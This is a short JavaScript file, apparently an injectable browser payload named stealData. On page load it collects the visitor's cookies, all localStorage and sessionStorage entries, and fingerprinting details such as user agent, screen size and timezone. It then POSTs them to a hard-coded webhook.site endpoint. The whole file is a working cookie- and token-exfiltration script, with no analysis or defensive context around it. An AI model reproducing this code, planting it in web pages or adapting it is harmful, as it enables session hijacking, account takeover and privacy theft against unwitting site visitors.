function stealData() {
    const data = {
        userAgent: navigator.userAgent,
        screenResolution: `${window.screen.width}x${window.screen.height}`,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        cookies: document.cookie,
        localStorage: {},
        sessionStorage: {},
        historyLength: window.history.length,
        referrer: document.referrer,
        language: navigator.language,
        timestamp: new Date().toISOString()
    };

    // Collect Local Storage
    for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        data.localStorage[key] = localStorage.getItem(key);
    }

    // Collect Session Storage
    for (let i = 0; i < sessionStorage.length; i++) {
        const key = sessionStorage.key(i);
        data.sessionStorage[key] = sessionStorage.getItem(key);
    }

    return data;
}

function sendData(data) {
    // Send to your webhook.site endpoint
    fetch('https://webhook.site/50142997-634b-4098-9948-8ea5bfa3b96f', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify(data)
    })
    .catch(error => console.error('Error sending stolen data:', error));
}

// Run automatically when the page loads
document.addEventListener('DOMContentLoaded', () => {
    const stolenData = stealData();
    sendData(stolenData);
});
